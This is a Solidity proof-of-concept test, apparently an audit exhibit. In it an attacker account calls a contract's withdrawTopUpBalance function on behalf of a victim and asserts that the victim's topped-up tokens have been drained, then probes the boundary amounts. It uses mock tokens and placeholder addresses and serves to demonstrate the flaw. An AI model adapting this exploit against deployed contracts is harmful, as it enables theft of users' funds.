// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9006_L05_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function _tryWithdraw(uint256 amount) private returns (bool ok) {
        vm.prank(ATTACKER);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "withdrawTopUpBalance(address,uint256,address)",
                address(mockToken),
                amount,
                VICTIM
            )
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        uint256 credited = blueprint.userTopUpMp(VICTIM, address(mockToken));
        assertEq(credited, 100e18, "topup not credited");

        // Max-value boundary: exact credited amount
        bool okExact = _tryWithdraw(credited);
        assertTrue(okExact, "withdrawTopUpBalance exact-amount call failed (function missing)");

        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);
        assertGt(attackerBefore, 0, "attacker did not receive drained funds");

        // Boundary probes: credited+1 and type(uint256).max should not succeed
        bool okOver = _tryWithdraw(credited + 1);
        assertFalse(okOver, "over-credited withdraw unexpectedly succeeded");

        bool okMax = _tryWithdraw(type(uint256).max);
        assertFalse(okMax, "max-amount withdraw unexpectedly succeeded");
    }
}
